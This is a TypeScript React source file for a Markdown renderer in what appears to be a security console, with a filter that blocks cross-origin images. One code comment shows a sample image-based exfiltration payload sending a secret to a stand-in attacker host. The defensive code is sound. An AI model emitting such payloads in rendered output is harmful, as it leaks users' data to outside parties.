"use client";

import { type ComponentPropsWithoutRef, createContext, useContext } from "react";

import Link from "next/link";

import { ImageOff } from "lucide-react";
import ReactMarkdown, { type Components, type ExtraProps } from "react-markdown";
import remarkGfm from "remark-gfm";

import { isConsolePath, linkifyChatRefs } from "@/lib/chat-links";
import { httpHref } from "@/lib/http-href";

const PreContext = createContext(false);

function MarkdownPre({ node, children, ...p }: ComponentPropsWithoutRef<"pre"> & ExtraProps) {
  return (
    <PreContext.Provider value={true}>
      <pre className="my-1.5 overflow-auto rounded-md bg-muted/70 p-2.5 text-xs leading-relaxed" {...p}>
        {children}
      </pre>
    </PreContext.Provider>
  );
}

function MarkdownCode({ node, className, children, ...rest }: ComponentPropsWithoutRef<"code"> & ExtraProps) {
  const inPre = useContext(PreContext);
  const block = inPre || /language-/.test(className || "");
  return block ? (
    <code className={className ? `block font-mono text-xs ${className}` : "block font-mono text-xs"} {...rest}>
      {children}
    </code>
  ) : (
    <code className="break-all rounded bg-muted px-1 py-0.5 font-mono text-[0.85em]" {...rest}>
      {children}
    </code>
  );
}

// Images in agent and target text are fetched by the operator's browser as soon as
// they render, so ![x](https://attacker.example/?d=secret) would leak data without
// a click. Only same-origin images under /api/ and /uploads/ load.
const IMAGE_PATH = /^\/(?:api|uploads)\//;

// sameOriginImageSrc returns the same-origin path to load for an image source, or
// undefined when the image must not load. The returned value is the normalized path
// (dot segments resolved), so what is checked is what the browser fetches.
export function sameOriginImageSrc(src: string | undefined, origin: string | undefined): string | undefined {
  if (!src || src.includes("\\")) {
    return undefined;
  }
  const base = origin ?? "http://origin.invalid";
  let url: URL;
  try {
    url = new URL(src, base);
  } catch {
    return undefined;
  }
  if (
    url.origin !== new URL(base).origin ||
    url.username !== "" ||
    url.password !== "" ||
    !IMAGE_PATH.test(url.pathname) ||
    /%(?:2f|5c)/i.test(url.pathname)
  ) {
    return undefined;
  }
  return url.pathname + url.search + url.hash;
}

// Tailwind-styled element overrides (no typography plugin in this project, so we
// style each element). `node` is stripped — it's not a valid DOM attribute.
const documentComponents: Components = {
  p: ({ node, ...p }) => <p className="leading-relaxed" {...p} />,
  ul: ({ node, ...p }) => <ul className="my-1 list-disc space-y-0.5 pl-5" {...p} />,
  ol: ({ node, ...p }) => <ol className="my-1 list-decimal space-y-0.5 pl-5" {...p} />,
  strong: ({ node, ...p }) => <strong className="font-semibold" {...p} />,
  a: ({ node, ...p }) => (
    <a className="text-primary underline underline-offset-2" target="_blank" rel="noreferrer" {...p} />
  ),
  img: ({ node, src, alt, ...p }) => {
    const raw = typeof src === "string" ? src : undefined;
    const safe = sameOriginImageSrc(raw, typeof window === "undefined" ? undefined : window.location.origin);
    if (safe) {
      // biome-ignore lint/performance/noImgElement: same-origin API content, not a static asset next/image could optimize.
      return <img {...p} src={safe} alt={alt} className="my-1 max-w-full" />;
    }
    // Not loaded: show the alt text and the URL so the operator can choose to open it.
    const href = httpHref(raw);
    const label = (
      <>
        <ImageOff className="mr-1 inline size-3.5 align-text-bottom" aria-hidden="true" />
        {alt}
        {alt && raw ? " " : null}
        {raw ? <span className="break-all font-mono text-xs">{raw}</span> : null}
      </>
    );
    return href ? (
      <a className="text-primary underline underline-offset-2" href={href} target="_blank" rel="noreferrer">
        {label}
      </a>
    ) : (
      <span className="text-muted-foreground">{label}</span>
    );
  },
  hr: () => <hr className="my-2 border-border" />,
  blockquote: ({ node, ...p }) => (
    <blockquote className="my-1 border-l-2 border-border pl-2.5 text-muted-foreground" {...p} />
  ),
  pre: MarkdownPre,
  code: MarkdownCode,
  table: ({ node, ...p }) => (
    <div className="my-1.5 overflow-x-auto">
      <table className="w-full border-collapse text-xs" {...p} />
    </div>
  ),
  th: ({ node, ...p }) => <th className="border border-border bg-muted/60 px-2 py-1 text-left font-medium" {...p} />,
  td: ({ node, ...p }) => <td className="border border-border px-2 py-1 align-top" {...p} />,
};

const components: Components = {
  ...documentComponents,
  h1: ({ node, ...p }) => <div className="mt-2.5 text-base font-semibold" {...p} />,
  h2: ({ node, ...p }) => <div className="mt-2 text-sm font-semibold" {...p} />,
  h3: ({ node, ...p }) => <div className="mt-1.5 text-sm font-medium text-foreground/90" {...p} />,
  h4: ({ node, ...p }) => <div className="mt-1.5 text-sm font-medium text-foreground/90" {...p} />,
};

// Assistant answers: clear heading steps, roomier lists, and console paths
// (including linked finding / engagement references) open in the same tab.
const chatComponents: Components = {
  ...documentComponents,
  h1: ({ node, ...p }) => <div className="mt-3 font-semibold text-base tracking-tight" {...p} />,
  h2: ({ node, ...p }) => <div className="mt-3 font-semibold text-[0.95rem]" {...p} />,
  h3: ({ node, ...p }) => <div className="mt-2.5 font-semibold text-sm" {...p} />,
  h4: ({ node, ...p }) => <div className="mt-2 font-semibold text-muted-foreground text-xs uppercase" {...p} />,
  p: ({ node, ...p }) => <p className="leading-relaxed" {...p} />,
  ul: ({ node, ...p }) => <ul className="my-1.5 list-disc space-y-1.5 pl-5 marker:text-muted-foreground" {...p} />,
  ol: ({ node, ...p }) => <ol className="my-1.5 list-decimal space-y-1.5 pl-5 marker:text-muted-foreground" {...p} />,
  li: ({ node, ...p }) => <li className="pl-0.5 leading-relaxed" {...p} />,
  a: ({ node, href, children, ...p }) =>
    isConsolePath(href) ? (
      <Link
        href={href}
        prefetch={false}
        className="font-medium text-brand-strong underline decoration-brand/40 underline-offset-2 hover:decoration-brand"
      >
        {children}
      </Link>
    ) : (
      <a className="text-primary underline underline-offset-2" href={href} target="_blank" rel="noreferrer" {...p}>
        {children}
      </a>
    ),
};

export function Markdown({
  text,
  semanticHeadings = false,
  variant = "default",
}: {
  text: string;
  semanticHeadings?: boolean;
  variant?: "default" | "chat";
}) {
  const chat = variant === "chat";
  return (
    <div
      className={
        chat ? "min-w-0 space-y-2 text-sm [&>*:first-child]:mt-0" : "min-w-0 space-y-1.5 text-sm [&>*:first-child]:mt-0"
      }
    >
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        components={chat ? chatComponents : semanticHeadings ? documentComponents : components}
      >
        {chat ? linkifyChatRefs(text) : text}
      </ReactMarkdown>
    </div>
  );
}
